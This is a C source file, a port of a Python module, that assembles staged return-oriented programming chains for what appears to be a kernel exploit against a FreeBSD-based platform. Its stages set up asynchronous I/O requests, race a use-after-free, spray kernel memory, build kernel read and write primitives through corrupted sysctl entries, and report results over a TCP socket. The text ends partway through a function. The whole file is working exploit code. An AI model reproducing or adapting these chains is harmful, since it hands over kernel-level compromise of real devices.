/* Port of chains/relapse_stages.py (RelapseStageMixin). See bp_relapse_stages.h. */
#include "bp_relapse_stages.h"
#include <string.h>

int bp_sctx_init(bp_sctx *c, const bp_fw_t *f, uint64_t N, uint64_t LC,
                 uint64_t LK_base, uint64_t kbase, int next_b) {
    if (!f->sn || !f->lc || !f->lk) return -1;
    c->f = f; c->N = N; c->LC = LC; c->LK_base = LK_base; c->kbase = kbase;
    uint64_t BUF = N + f->sn->buf_recv;
    c->CONN_FD_LOC = BUF + 0x1000;
    c->SCRATCH = BUF + 0x2000;
    uint64_t CHAIN_A = N + f->sn->buf_recv + 0x7E90;
    uint64_t CHAIN_B = N + f->sn->buf_recv + 0x41E90;
    c->cur_dest    = next_b ? CHAIN_B : CHAIN_A;
    c->reload_dest = next_b ? CHAIN_A : CHAIN_B;
    c->reload_size = 0xC000;
    c->ro = f->rp;
    c->tune = &bp_relapse_tune;
    c->fw_str = f->fw;
    return 0;
}

#define SN (c->f->sn)
#define LK (c->f->lk)
#define LC_ (c->f->lc)
#define NEWROP() bp_rop_init(r, c->f, c->N, c->LC, c->LK_base, \
                             c->cur_dest + 0x50, c->CONN_FD_LOC)
#define RELOAD() bp_rop_reload_loop(r, c->reload_dest, c->reload_size, \
                                    c->CONN_FD_LOC, 0, NULL, NULL)
#define DONE()   do { return bp_rop_build(r, 0, len); } while (0)

static uint64_t kaddr(bp_sctx *c, uint64_t rva) { return c->kbase + rva; }

/* ── shared emit helpers ── */
static void emit_aio_read_on_fd(bp_rop *r, uint64_t fd_addr, uint64_t req_buf,
                                uint64_t sink_buf, uint64_t id_out) {
    uint64_t LOAD = bp_rop_lc(r, r->f->lc->load_rdi);
    bp_rop_pop_rax(r, 0);        bp_rop_pop_rdi(r, req_buf);        bp_rop_store(r);
    bp_rop_pop_rax(r, 1);        bp_rop_pop_rdi(r, req_buf + 0x08); bp_rop_store(r);
    bp_rop_pop_rax(r, sink_buf); bp_rop_pop_rdi(r, req_buf + 0x10); bp_rop_store(r);
    bp_rop_pop_rax(r, 0);        bp_rop_pop_rdi(r, req_buf + 0x18); bp_rop_store(r);
    bp_rop_pop_rdi(r, fd_addr);  bp_rop_qw(r, LOAD);
    bp_rop_pop_rdi(r, req_buf + 0x20); bp_rop_store(r);
    bp_rop_align(r);
    bp_rop_pop_rdi(r, req_buf); bp_rop_pop_rsi(r, 1);
    bp_rop_pop_rdx(r, 3); bp_rop_pop_rcx(r, id_out);
    bp_rop_call_lk(r, r->f->lk->aio_submit_read);
}

static void emit_socketpair_aio(bp_rop *r, uint64_t pair_addr, uint64_t req_buf,
                                uint64_t sink_buf, uint64_t id_out) {
    uint64_t LOAD = bp_rop_lc(r, r->f->lc->load_rdi);
    bp_rop_align(r);
    bp_rop_pop_rdi(r, BP_AF_UNIX); bp_rop_pop_rsi(r, BP_SOCK_STREAM);
    bp_rop_pop_rdx(r, 0); bp_rop_pop_rcx(r, pair_addr);
    bp_rop_call_lk(r, r->f->lk->socketpair);
    bp_rop_pop_rax(r, 0);        bp_rop_pop_rdi(r, req_buf + 0x00); bp_rop_store(r);
    bp_rop_pop_rax(r, 1);        bp_rop_pop_rdi(r, req_buf + 0x08); bp_rop_store(r);
    bp_rop_pop_rax(r, sink_buf); bp_rop_pop_rdi(r, req_buf + 0x10); bp_rop_store(r);
    bp_rop_pop_rax(r, 0);        bp_rop_pop_rdi(r, req_buf + 0x18); bp_rop_store(r);
    bp_rop_pop_rdi(r, pair_addr); bp_rop_qw(r, LOAD);
    bp_rop_pop_rdi(r, req_buf + 0x20); bp_rop_store(r);
    bp_rop_align(r);
    bp_rop_pop_rdi(r, req_buf); bp_rop_pop_rsi(r, 1);
    bp_rop_pop_rdx(r, 3); bp_rop_pop_rcx(r, id_out);
    bp_rop_call_lk(r, r->f->lk->aio_submit_read);
}

static void emit_cpuset_jop(bp_rop *r, uint64_t syscall_nr, uint64_t mask_addr) {
    bp_rop_align(r);
    bp_rop_set_r8(r, mask_addr);
    bp_rop_pop_rax(r, syscall_nr);
    bp_rop_pop_rdi(r, 3);
    bp_rop_pop_rsi(r, 1);
    bp_rop_pop_rdx(r, 0xFFFFFFFFFFFFFFFFULL);
    bp_rop_pop_rcx(r, 0x10);
    bp_rop_qw(r, bp_rop_lk(r, r->f->lk->clean_syscall));
}

static void place_cstr(bp_rop *r, const char *s, size_t *off_out) {
    *off_out = bp_rop_place(r, s, strlen(s) + 1);
}

/* ── stages ── */

STAGE(relocate_workarea, uint64_t size) {
    NEWROP();
    bp_rop_align(r);
    bp_rop_set_r8(r, 0xFFFFFFFF);
    bp_rop_pop_rdi(r, 0);
    bp_rop_pop_rsi(r, size);
    bp_rop_pop_rdx(r, 3);
    bp_rop_pop_rcx(r, 0x1002);
    bp_rop_call_lk(r, LK->mmap);
    size_t result_store_slot = bp_rop_pos(r) + 8;
    bp_rop_pop_rdi(r, 0);
    bp_rop_store(r);

    size_t send_buf_slot = bp_rop_tcp_send(r, 8);

    bp_rop_align(r);
    size_t fd_copy_dst = bp_rop_pos(r) + 8;
    bp_rop_pop_rdi(r, 0);
    bp_rop_pop_rsi(r, c->CONN_FD_LOC);
    bp_rop_pop_rdx(r, 8);
    bp_rop_call_n(r, SN->plt_memcpy);

    bp_rop_align(r);
    bp_rop_set_r8(r, 0);
    bp_rop_pop_rax(r, 0x1D);
    size_t selected_fd_slot = bp_rop_target(r);
    bp_rop_pop_rdi(r, 0);
    size_t selected_buf_slot = bp_rop_pos(r) + 8;
    bp_rop_pop_rsi(r, 0);
    bp_rop_pop_rdx(r, 8);
    bp_rop_pop_rcx(r, 0x40);
    bp_rop_qw(r, bp_rop_lk(r, LK->clean_syscall));
    bp_rop_set(r, fd_copy_dst, bp_rop_addr(r, selected_fd_slot));

    size_t source_slots[2];
    bp_rop_reload_loop_selected(r, c->reload_size, c->CONN_FD_LOC, source_slots);

    size_t result_data = bp_rop_zeros_blk(r, 8);
    size_t selected_data = bp_rop_zeros_blk(r, 8);
    bp_rop_set(r, result_store_slot, bp_rop_addr(r, result_data));
    bp_rop_set(r, send_buf_slot, bp_rop_addr(r, result_data));
    bp_rop_set(r, selected_buf_slot, bp_rop_addr(r, selected_data));
    bp_rop_set(r, source_slots[0], bp_rop_addr(r, selected_data));
    bp_rop_set(r, source_slots[1], bp_rop_addr(r, selected_data));
    DONE();
}

STAGE(copy_conn_fd, uint64_t new_fd_loc) {
    NEWROP();
    bp_rop_align(r);
    bp_rop_pop_rdi(r, new_fd_loc);
    bp_rop_pop_rsi(r, c->CONN_FD_LOC);
    bp_rop_pop_rdx(r, 8);
    bp_rop_call_n(r, SN->plt_memcpy);
    size_t send_buf_slot = bp_rop_tcp_send(r, 8);
    bp_rop_set(r, send_buf_slot, new_fd_loc);
    RELOAD();
    DONE();
}

STAGE(aio_cleanup, const uint8_t *ids_data, int count) {
    NEWROP();
    uint64_t S = c->SCRATCH;
    uint64_t ids_addr = S + 0x1200, states_buf = S + 0x1400, result = S + 0x1F00;
    for (int i = 0; i < count; i++) {
        uint32_t gid = bp_rle32(ids_data + i * 4);
        bp_rop_pop_rax(r, gid);
        bp_rop_pop_rdi(r, ids_addr + i * 4); bp_rop_store(r);
    }
    bp_rop_align(r);
    bp_rop_pop_rdi(r, ids_addr); bp_rop_pop_rsi(r, count); bp_rop_pop_rdx(r, states_buf);
    bp_rop_call_lk(r, LK->aio_multi_cancel);
    bp_rop_pop_rdi(r, result); bp_rop_store(r);
    bp_rop_pop_rax(r, 0);
    bp_rop_pop_rdi(r, result + 4); bp_rop_store(r);
    size_t buf_slot = bp_rop_tcp_send(r, 8);
    bp_rop_set(r, buf_slot, result);
    RELOAD();
    DONE();
}

STAGE(close_fds, const int32_t *fds, int n) {
    NEWROP();
    uint64_t S = c->SCRATCH, result = S + 0x1F00;
    for (int i = 0; i < n; i++) {
        bp_rop_align(r);
        bp_rop_pop_rdi(r, (uint32_t)fds[i]);
        bp_rop_call_lk(r, LK->close);
    }
    bp_rop_pop_rax(r, n);
    bp_rop_pop_rdi(r, result); bp_rop_store(r);
    size_t buf_slot = bp_rop_tcp_send(r, 4);
    bp_rop_set(r, buf_slot, result);
    RELOAD();
    DONE();
}

STAGE(get_affinity) {
    NEWROP();
    uint64_t S = c->SCRATCH, mask_addr = S + 0x1E80, result_addr = S + 0x1F20;
    bp_rop_pop_rax(r, 0);
    bp_rop_pop_rdi(r, mask_addr); bp_rop_store(r);
    bp_rop_pop_rdi(r, mask_addr + 8); bp_rop_store(r);
    emit_cpuset_jop(r, 0x1E7, mask_addr);
    bp_rop_pop_rdi(r, result_addr); bp_rop_store(r);
    size_t rv_slot = bp_rop_tcp_send(r, 4);
    bp_rop_set(r, rv_slot, result_addr);
    size_t mk_slot = bp_rop_tcp_send(r, 16);
    bp_rop_set(r, mk_slot, mask_addr);
    RELOAD();
    DONE();
}

STAGE(park_workers, int batch_idx, int n_per_batch) {
    NEWROP();
    uint64_t S = c->SCRATCH;
    uint64_t park_fd_addr = S + 0x700, pair_buf = S + 0x710, req_buf = S + 0x720,
             sink_buf = S + 0x760, park_ids = S + 0x780;
    if (batch_idx == 0) {
        bp_rop_align(r);
        bp_rop_pop_rdi(r, BP_AF_UNIX); bp_rop_pop_rsi(r, BP_SOCK_STREAM);
        bp_rop_pop_rdx(r, 0); bp_rop_pop_rcx(r, pair_buf);
        bp_rop_call_lk(r, LK->socketpair);
        uint64_t LOAD = bp_rop_lc(r, LC_->load_rdi);
        bp_rop_pop_rdi(r, pair_buf); bp_rop_qw(r, LOAD);
        bp_rop_pop_rdi(r, park_fd_addr); bp_rop_store(r);
    }
    for (int i = 0; i < n_per_batch; i++)
        emit_aio_read_on_fd(r, park_fd_addr, req_buf, sink_buf,
                            park_ids + (batch_idx * n_per_batch + i) * 4);
    bp_rop_pop_rax(r, 0x0BADC0DE + batch_idx);
    bp_rop_pop_rdi(r, S + 0x1F20); bp_rop_store(r);
    size_t buf_slot = bp_rop_tcp_send(r, 4);
    bp_rop_set(r, buf_slot, S + 0x1F20);
    size_t buf_slot2 = bp_rop_tcp_send(r, 8);
    bp_rop_set(r, buf_slot2, pair_buf);
    RELOAD();
    DONE();
}

STAGE(setup_batch, int batch_idx, int n_per_batch) {
    NEWROP();
    int n = n_per_batch;
    uint64_t S = c->SCRATCH;
    uint64_t pair_buf = S + batch_idx * n * 8, sink_buf = S + 0x800,
             req_buf = S + 0x840, claim_ids = S + 0x900, states_buf = S + 0xB00;
    for (int i = 0; i < n; i++)
        emit_socketpair_aio(r, pair_buf + i * 8, req_buf, sink_buf, claim_ids + i * 4);
    bp_rop_sleep(r, 200000);
    bp_rop_align(r);
    bp_rop_pop_rdi(r, claim_ids); bp_rop_pop_rsi(r, n); bp_rop_pop_rdx(r, states_buf);
    bp_rop_call_lk(r, LK->aio_multi_poll);
    bp_rop_pop_rax(r, n);
    bp_rop_pop_rdi(r, S + 0x1F20); bp_rop_store(r);
    size_t b1 = bp_rop_tcp_send(r, 4);     bp_rop_set(r, b1, S + 0x1F20);
    size_t b2 = bp_rop_tcp_send(r, n * 4); bp_rop_set(r, b2, claim_ids);
    size_t b3 = bp_rop_tcp_send(r, n * 4); bp_rop_set(r, b3, states_buf);
    size_t b4 = bp_rop_tcp_send(r, n * 8); bp_rop_set(r, b4, pair_buf);
    RELOAD();
    DONE();
}

STAGE(race_load, const uint8_t *group_ids_data, int group_count,
      uint64_t target1_rva, uint64_t target2_rva) {
    NEWROP();
    uint64_t S = c->SCRATCH;
    uint64_t nodes_buf = S + 0xC00, group_ids_addr = S + 0x1200,
             timeout_buf = S + 0x1F00, template = S + 0x1F30;
    uint64_t req_size = BP_AIO_REQ_SIZE;
    uint64_t n_reqs = c->tune->requests;
    for (int i = 0; i < group_count; i++) {
        uint32_t gid = bp_rle32(group_ids_data + i * 4);
        bp_rop_pop_rax(r, gid);
        bp_rop_pop_rdi(r, group_ids_addr + i * 4); bp_rop_store(r);
    }
    bp_rop_pop_rax(r, c->tune->wait_timeout_us);
    bp_rop_pop_rdi(r, timeout_buf); bp_rop_store(r);
    bp_rop_pop_rax(r, 0);
    bp_rop_pop_rdi(r, timeout_buf + 8); bp_rop_store(r);
    bp_rop_pop_rax(r, 0);
    bp_rop_pop_rdi(r, template + 0x00); bp_rop_store(r);
    bp_rop_pop_rdi(r, template + 0x08); bp_rop_store(r);
    bp_rop_pop_rdi(r, template + 0x10); bp_rop_store(r);
    bp_rop_pop_rdi(r, template + 0x18); bp_rop_store(r);
    bp_rop_pop_rax(r, 0xFFFFFFFF);
    bp_rop_pop_rdi(r, template + 0x20); bp_rop_store(r);
    for (uint64_t i = 0; i < n_reqs; i++) {
        bp_rop_align(r);
        bp_rop_pop_rdi(r, nodes_buf + i * req_size);
        bp_rop_pop_rsi(r, template);
        bp_rop_pop_rdx(r, req_size);
        bp_rop_call_n(r, SN->plt_memcpy);
    }
    bp_rop_pop_rax(r, kaddr(c, target1_rva));
    bp_rop_pop_rdi(r, nodes_buf + 0x00); bp_rop_store(r);
    bp_rop_pop_rax(r, kaddr(c, target2_rva));
    bp_rop_pop_rdi(r, nodes_buf + 0x08); bp_rop_store(r);
    bp_rop_pop_rax(r, kaddr(c, c->ro->node_mutex));
    bp_rop_pop_rdi(r, nodes_buf + 0x10); bp_rop_store(r);
    bp_rop_pop_rax(r, 0x0ACE0001);
    bp_rop_pop_rdi(r, S + 0x1F20); bp_rop_store(r);
    size_t buf_slot = bp_rop_tcp_send(r, 4);
    bp_rop_set(r, buf_slot, S + 0x1F20);
    RELOAD();
    DONE();
}

STAGE(race_fire, int group_count, int uaf_only) {
    NEWROP();
    uint64_t S = c->SCRATCH;
    uint64_t nodes_buf = S + 0xC00, group_ids_addr = S + 0x1200,
             states_buf = S + 0x1400, spray_ids = S + 0x1600, timeout_buf = S + 0x1F00;
    uint64_t req_size = BP_AIO_REQ_SIZE;
    uint64_t n_reqs = c->tune->requests;
    uint32_t churn_req = (uint32_t)((0x80000000ULL | ((n_reqs * req_size) << 16) | 0x4101) & 0xFFFFFFFF);
    if (!uaf_only)
        for (uint64_t i = 0; i < c->tune->churn_before; i++)
            bp_rop_ioctl_n(r, 0xFFFFFFFF, churn_req, nodes_buf);
    bp_rop_aio_multi_wait_mode0(r, group_ids_addr, group_count, states_buf, timeout_buf);
    bp_rop_pop_rdi(r, S + 0x1F20); bp_rop_store(r);
    if (!uaf_only) {
        for (uint64_t i = 0; i < c->tune->churn_after; i++)
            bp_rop_ioctl_n(r, 0xFFFFFFFF, churn_req, nodes_buf);
        for (uint64_t i = 0; i < c->tune->sprays; i++) {
            bp_rop_align(r);
            bp_rop_pop_rdi(r, nodes_buf); bp_rop_pop_rsi(r, n_reqs);
            bp_rop_pop_rdx(r, 3); bp_rop_pop_rcx(r, spray_ids + i * n_reqs * 4);
            bp_rop_call_lk(r, LK->aio_submit_read);
            if (i == 0) { bp_rop_pop_rdi(r, S + 0x1F24); bp_rop_store(r); }
        }
    }
    bp_rop_align(r);
    bp_rop_pop_rdi(r, group_ids_addr); bp_rop_pop_rsi(r, group_count);
    bp_rop_pop_rdx(r, states_buf);
    bp_rop_call_lk(r, LK->aio_multi_poll);
    size_t rv_slot = bp_rop_tcp_send(r, 8);
    bp_rop_set(r, rv_slot, S + 0x1F20);
    size_t st_slot = bp_rop_tcp_send(r, group_count * 4);
    bp_rop_set(r, st_slot, states_buf);
    RELOAD();
    DONE();
}

STAGE(name_to_mib, const char *name) {
    NEWROP();
    uint64_t S = c->SCRATCH;
    uint64_t mib_buf = S + 0x1E00, lenp = S + 0x1E40, name_mib = S + 0x1E50,
             result = S + 0x1F00, name_addr = S + 0x1E70;
    bp_rop_pop_rax(r, 0); bp_rop_pop_rdi(r, name_mib); bp_rop_store(r);
    bp_rop_pop_rax(r, 3); bp_rop_pop_rdi(r, name_mib + 4); bp_rop_store(r);
    bp_rop_pop_rax(r, 0x60); bp_rop_pop_rdi(r, lenp); bp_rop_store(r);
    size_t nb = strlen(name);
    for (size_t i = 0; i < nb; i += 8) {
        uint8_t chunk[8] = {0};
        for (size_t j = 0; j < 8 && i + j < nb; j++) chunk[j] = (uint8_t)name[i + j];
        bp_rop_pop_rax(r, bp_rle64(chunk));
        bp_rop_pop_rdi(r, name_addr + i); bp_rop_store(r);
    }
    if (nb % 8 == 0) {
        bp_rop_pop_rax(r, 0); bp_rop_pop_rdi(r, name_addr + nb); bp_rop_store(r);
    }
    bp_rop_align(r);
    bp_rop_pop_rdi(r, name_mib); bp_rop_pop_rsi(r, 2);
    bp_rop_pop_rdx(r, mib_buf); bp_rop_pop_rcx(r, lenp);
    bp_rop_call_lk(r, LK->sysctl_mib);
    bp_rop_pop_rdi(r, result); bp_rop_store(r);
    bp_rop_align(r);
    bp_rop_pop_rdi(r, result + 4); bp_rop_pop_rsi(r, mib_buf); bp_rop_pop_rdx(r, 16);
    bp_rop_call_n(r, SN->plt_memcpy);
    size_t buf_slot = bp_rop_tcp_send(r, 20);
    bp_rop_set(r, buf_slot, result);
    RELOAD();
    DONE();
}

STAGE(write_test, const char *name, uint32_t test_value) {
    NEWROP();
    uint64_t S = c->SCRATCH;
    uint64_t out_buf = S + 0x1F00, lenp = S + 0x1F10, val_buf = S + 0x1F18;
    bp_rop_pop_rax(r, 0);
    bp_rop_pop_rdi(r, out_buf); bp_rop_store(r);
    bp_rop_pop_rdi(r, out_buf + 4); bp_rop_store(r);
    bp_rop_pop_rax(r, 4);
    bp_rop_pop_rdi(r, lenp); bp_rop_store(r);
    bp_rop_align(r);
    size_t na_slot = bp_rop_pos(r) + 8;
    bp_rop_pop_rdi(r, 0); bp_rop_pop_rsi(r, out_buf); bp_rop_pop_rdx(r, lenp); bp_rop_pop_rcx(r, 0);
    bp_rop_call_lk(r, LK->sysctlbyname);
    bp_rop_pop_rdi(r, out_buf + 8); bp_rop_store(r);
    bp_rop_pop_rax(r, test_value);
    bp_rop_pop_rdi(r, val_buf); bp_rop_store(r);
    bp_rop_align(r);
    bp_rop_set_r8(r, 4);
    size_t nw_slot = bp_rop_pos(r) + 8;
    bp_rop_pop_rdi(r, 0); bp_rop_pop_rsi(r, 0); bp_rop_pop_rdx(r, 0); bp_rop_pop_rcx(r, val_buf);
    bp_rop_call_lk(r, LK->sysctlbyname);
    bp_rop_pop_rax(r, 4);
    bp_rop_pop_rdi(r, lenp); bp_rop_store(r);
    bp_rop_align(r);
    size_t nr_slot = bp_rop_pos(r) + 8;
    bp_rop_pop_rdi(r, 0); bp_rop_pop_rsi(r, out_buf + 4); bp_rop_pop_rdx(r, lenp); bp_rop_pop_rcx(r, 0);
    bp_rop_call_lk(r, LK->sysctlbyname);
    size_t buf_slot = bp_rop_tcp_send(r, 12);
    bp_rop_set(r, buf_slot, out_buf);
    RELOAD();
    size_t name_off; place_cstr(r, name, &name_off);
    bp_rop_set(r, na_slot, bp_rop_addr(r, name_off));
    bp_rop_set(r, nw_slot, bp_rop_addr(r, name_off));
    bp_rop_set(r, nr_slot, bp_rop_addr(r, name_off));
    DONE();
}

STAGE(cancel_read, const uint8_t *group_ids_data, int cancel_index, const char *name) {
    NEWROP();
    uint64_t S = c->SCRATCH;
    uint64_t states_buf = S + 0xD00, out_buf = S + 0x1F00, lenp = S + 0x1F10;
    uint32_t gid = bp_rle32(group_ids_data + cancel_index * 4);
    bp_rop_align(r);
    size_t cancel_rdi = bp_rop_pos(r) + 8;
    bp_rop_pop_rdi(r, 0); bp_rop_pop_rsi(r, 1); bp_rop_pop_rdx(r, states_buf);
    bp_rop_call_lk(r, LK->aio_multi_cancel);
    bp_rop_pop_rdi(r, out_buf); bp_rop_store(r);
    bp_rop_pop_rax(r, 4);
    bp_rop_pop_rdi(r, lenp); bp_rop_store(r);
    bp_rop_align(r);
    size_t na_slot = bp_rop_pos(r) + 8;
    bp_rop_pop_rdi(r, 0); bp_rop_pop_rsi(r, out_buf + 4); bp_rop_pop_rdx(r, lenp); bp_rop_pop_rcx(r, 0);
    bp_rop_call_lk(r, LK->sysctlbyname);
    size_t buf_slot = bp_rop_tcp_send(r, 8);
    bp_rop_set(r, buf_slot, out_buf);
    RELOAD();
    uint8_t gidb[4]; bp_wle32(gidb, gid);
    size_t gid_off = bp_rop_place(r, gidb, 4);
    size_t name_off; place_cstr(r, name, &name_off);
    bp_rop_set(r, cancel_rdi, bp_rop_addr(r, gid_off));
    bp_rop_set(r, na_slot, bp_rop_addr(r, name_off));
    DONE();
}

STAGE(cancel_and_test, const uint8_t *group_ids_data, int cancel_index,
      const char *name, uint32_t test_value) {
    NEWROP();
    uint64_t S = c->SCRATCH;
    uint64_t states_buf = S + 0xD00, out_buf = S + 0x1F00, lenp = S + 0x1F10, val_buf = S + 0x1F18;
    uint32_t gid = bp_rle32(group_ids_data + cancel_index * 4);
    bp_rop_align(r);
    size_t cancel_rdi = bp_rop_pos(r) + 8;
    bp_rop_pop_rdi(r, 0);
    bp_rop_pop_rsi(r, 1); bp_rop_pop_rdx(r, states_buf);
    bp_rop_call_lk(r, LK->aio_multi_cancel);
    bp_rop_pop_rax(r, 4);
    bp_rop_pop_rdi(r, lenp); bp_rop_store(r);
    bp_rop_align(r);
    size_t na_slot = bp_rop_pos(r) + 8;
    bp_rop_pop_rdi(r, 0); bp_rop_pop_rsi(r, out_buf); bp_rop_pop_rdx(r, lenp); bp_rop_pop_rcx(r, 0);
    bp_rop_call_lk(r, LK->sysctlbyname);
    bp_rop_pop_rax(r, test_value);
    bp_rop_pop_rdi(r, val_buf); bp_rop_store(r);
    bp_rop_align(r);
    bp_rop_set_r8(r, 4);
    size_t nw_slot = bp_rop_pos(r) + 8;
    bp_rop_pop_rdi(r, 0); bp_rop_pop_rsi(r, 0); bp_rop_pop_rdx(r, 0); bp_rop_pop_rcx(r, val_buf);
    bp_rop_call_lk(r, LK->sysctlbyname);
    bp_rop_pop_rax(r, 4);
    bp_rop_pop_rdi(r, lenp); bp_rop_store(r);
    bp_rop_align(r);
    size_t nr_slot = bp_rop_pos(r) + 8;
    bp_rop_pop_rdi(r, 0); bp_rop_pop_rsi(r, out_buf + 4); bp_rop_pop_rdx(r, lenp); bp_rop_pop_rcx(r, 0);
    bp_rop_call_lk(r, LK->sysctlbyname);
    bp_rop_pop_rdi(r, out_buf + 8); bp_rop_store(r);
    size_t buf_slot = bp_rop_tcp_send(r, 12);
    bp_rop_set(r, buf_slot, out_buf);
    RELOAD();
    uint8_t gidb[4]; bp_wle32(gidb, gid);
    size_t gid_off = bp_rop_place(r, gidb, 4);
    size_t name_off; place_cstr(r, name, &name_off);
    bp_rop_set(r, cancel_rdi, bp_rop_addr(r, gid_off));
    bp_rop_set(r, na_slot, bp_rop_addr(r, name_off));
    bp_rop_set(r, nw_slot, bp_rop_addr(r, name_off));
    bp_rop_set(r, nr_slot, bp_rop_addr(r, name_off));
    DONE();
}

STAGE(kread_batch, const uint64_t *addrs, int n) {
    NEWROP();
    uint64_t S = c->SCRATCH, result_buf = S + 0x1E00, lenp = S + 0x1F10;
    size_t na_slots[16], nb_slots[16], va_slots[16];
    uint32_t va_lo[16];
    for (int i = 0; i < n; i++) {
        uint32_t lo = (uint32_t)(addrs[i] & 0xFFFFFFFF);
        uint64_t out_off = result_buf + i * 8;
        bp_rop_align(r);
        bp_rop_set_r8(r, 4);
        na_slots[i] = bp_rop_pos(r) + 8;
        bp_rop_pop_rdi(r, 0);
        bp_rop_pop_rsi(r, 0); bp_rop_pop_rdx(r, 0);
        va_slots[i] = bp_rop_pos(r) + 8;
        bp_rop_pop_rcx(r, 0);
        bp_rop_call_lk(r, LK->sysctlbyname);
        va_lo[i] = lo;
        bp_rop_pop_rax(r, 4);
        bp_rop_pop_rdi(r, lenp); bp_rop_store(r);
        bp_rop_align(r);
        nb_slots[i] = bp_rop_pos(r) + 8;
        bp_rop_pop_rdi(r, 0);
        bp_rop_pop_rsi(r, out_off); bp_rop_pop_rdx(r, lenp);
        bp_rop_pop_rcx(r, 0);
        bp_rop_call_lk(r, LK->sysctlbyname);
    }
    size_t buf_slot = bp_rop_tcp_send(r, n * 8);
    bp_rop_set(r, buf_slot, result_buf);
    bp_rop_sleep(r, 50000);
    RELOAD();
    size_t name_a_off = bp_rop_place(r, "kern.smp.cpus\x00", 14);
    size_t name_b_off = bp_rop_place(r, "kern.smp.maxcpus\x00", 17);
    for (int i = 0; i < n; i++) bp_rop_set(r, na_slots[i], bp_rop_addr(r, name_a_off));
    for (int i = 0; i < n; i++) bp_rop_set(r, nb_slots[i], bp_rop_addr(r, name_b_off));
    for (int i = 0; i < n; i++) {
        uint8_t vb[4]; bp_wle32(vb, va_lo[i]);
        size_t voff = bp_rop_place(r, vb, 4);
        bp_rop_set(r, va_slots[i], bp_rop_addr(r, voff));
    }
    DONE();
}

STAGE(kwrite32, uint64_t addr, uint32_t value) {
    NEWROP();
    uint64_t S = c->SCRATCH;
    bp_rop_align(r);
    bp_rop_set_r8(r, 4);
    size_t na_slot = bp_rop_pos(r) + 8;
    bp_rop_pop_rdi(r, 0); bp_rop_pop_rsi(r, 0); bp_rop_pop_rdx(r, 0);
    size_t va_slot = bp_rop_pos(r) + 8;
    bp_rop_pop_rcx(r, 0);
    bp_rop_call_lk(r, LK->sysctlbyname);
    bp_rop_align(r);
    bp_rop_set_r8(r, 4);
    size_t nb_slot = bp_rop_pos(r) + 8;
    bp_rop_pop_rdi(r, 0); bp_rop_pop_rsi(r, 0); bp_rop_pop_rdx(r, 0);
    size_t vw_slot = bp_rop_pos(r) + 8;
    bp_rop_pop_rcx(r, 0);
    bp_rop_call_lk(r, LK->sysctlbyname);
    bp_rop_pop_rax(r, 1);
    bp_rop_pop_rdi(r, S + 0x1F20); bp_rop_store(r);
    size_t buf_slot = bp_rop_tcp_send(r, 1);
    bp_rop_set(r, buf_slot, S + 0x1F20);
    bp_rop_sleep(r, 50000);
    RELOAD();
    size_t na = bp_rop_place(r, "kern.smp.cpus\x00", 14);
    size_t nb = bp_rop_place(r, "kern.smp.maxcpus\x00", 17);
    uint8_t vb[4];
    bp_wle32(vb, (uint32_t)(addr & 0xFFFFFFFF)); size_t va = bp_rop_place(r, vb, 4);
    bp_wle32(vb, value); size_t vw = bp_rop_place(r, vb, 4);
    bp_rop_set(r, na_slot, bp_rop_addr(r, na));
    bp_rop_set(r, nb_slot, bp_rop_addr(r, nb));
    bp_rop_set(r, va_slot, bp_rop_addr(r, va));
    bp_rop_set(r, vw_slot, bp_rop_addr(r, vw));
    DONE();
}

STAGE(kwrite32_batch, const uint64_t *addrs, const uint32_t *values, int n) {
    NEWROP();
    uint64_t S = c->SCRATCH;
    size_t na_slots[16], nb_slots[16], va_slots[16], vw_slots[16];
    for (int i = 0; i < n; i++) {
        bp_rop_align(r);
        bp_rop_set_r8(r, 4);
        na_slots[i] = bp_rop_pos(r) + 8;
        bp_rop_pop_rdi(r, 0); bp_rop_pop_rsi(r, 0); bp_rop_pop_rdx(r, 0);
        va_slots[i] = bp_rop_pos(r) + 8;
        bp_rop_pop_rcx(r, 0);
        bp_rop_call_lk(r, LK->sysctlbyname);
        bp_rop_align(r);
        bp_rop_set_r8(r, 4);
        nb_slots[i] = bp_rop_pos(r) + 8;
        bp_rop_pop_rdi(r, 0); bp_rop_pop_rsi(r, 0); bp_rop_pop_rdx(r, 0);
        vw_slots[i] = bp_rop_pos(r) + 8;
        bp_rop_pop_rcx(r, 0);
        bp_rop_call_lk(r, LK->sysctlbyname);
    }
    bp_rop_pop_rax(r, 1);
    bp_rop_pop_rdi(r, S + 0x1F20); bp_rop_store(r);
    size_t buf_slot = bp_rop_tcp_send(r, 1);
    bp_rop_set(r, buf_slot, S + 0x1F20);
    bp_rop_sleep(r, 50000);
    RELOAD();
    size_t na = bp_rop_place(r, "kern.smp.cpus\x00", 14);
    size_t nb = bp_rop_place(r, "kern.smp.maxcpus\x00", 17);
    for (int i = 0; i < n; i++) {
        uint8_t vb[4];
        bp_wle32(vb, (uint32_t)(addrs[i] & 0xFFFFFFFF)); size_t va = bp_rop_place(r, vb, 4);
        bp_wle32(vb, values[i]); size_t vw = bp_rop_place(r, vb, 4);
        bp_rop_set(r, na_slots[i], bp_rop_addr(r, na));
        bp_rop_set(r, nb_slots[i], bp_rop_addr(r, nb));
        bp_rop_set(r, va_slots[i], bp_rop_addr(r, va));
        bp_rop_set(r, vw_slots[i], bp_rop_addr(r, vw));
    }
    DONE();
}

STAGE(kwrite32_oidc, uint32_t value) {
    NEWROP();
    uint64_t S = c->SCRATCH;
    bp_rop_align(r);
    bp_rop_set_r8(r, 4);
    size_t nc_slot = bp_rop_pos(r) + 8;
    bp_rop_pop_rdi(r, 0); bp_rop_pop_rsi(r, 0); bp_rop_pop_rdx(r, 0);
    size_t vc_slot = bp_rop_pos(r) + 8;
    bp_rop_pop_rcx(r, 0);
    bp_rop_call_lk(r, LK->sysctlbyname);
    bp_rop_pop_rax(r, 1);
    bp_rop_pop_rdi(r, S + 0x1F20); bp_rop_store(r);
    size_t buf_slot = bp_rop_tcp_send(r, 1);
    bp_rop_set(r, buf_slot, S + 0x1F20);
    bp_rop_sleep(r, 50000);
    RELOAD();
    size_t nc = bp_rop_place(r, "p1003_1b.priority_scheduling\x00", 29);
    uint8_t vb[4]; bp_wle32(vb, value);
    size_t vo = bp_rop_place(r, vb, 4);
    bp_rop_set(r, nc_slot, bp_rop_addr(r, nc));
    bp_rop_set(r, vc_slot, bp_rop_addr(r, vo));
    DONE();
}

STAGE(jitshm_create, uint64_t size) {
    NEWROP();
    uint64_t S = c->SCRATCH, result = S + 0x1E00, name_buf = S + 0x1D00;
    bp_rop_pop_rax(r, 0);
    bp_rop_pop_rdi(r, name_buf); bp_rop_store(r);
    bp_rop_align(r);
    bp_rop_pop_rax(r, 0x215);
